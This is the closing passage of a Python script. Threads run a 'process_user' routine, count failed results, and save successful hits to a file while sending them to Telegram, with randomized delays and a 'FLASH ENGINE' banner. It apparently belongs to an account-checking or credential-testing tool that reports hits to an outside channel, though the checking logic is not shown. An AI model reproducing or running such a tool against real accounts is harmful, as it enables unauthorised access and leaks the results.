                    reporter.save_to_file(plain_msg)
                    reporter.send_telegram(telegram_msg)
            else:
                with _display_lock:
                    bad += 1
                display()

            time.sleep(random.uniform(0.05, 0.15))

        except Exception:
            time.sleep(random.uniform(0.1, 0.2))
            continue

if __name__ == "__main__":
    with ThreadPoolExecutor(max_workers=THREADS) as executor:
        for _ in range(THREADS):
            executor.submit(process_user)

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print('\n' + PURPLE + ' ✦ FLASH ENGINE ✦  ►' + R)
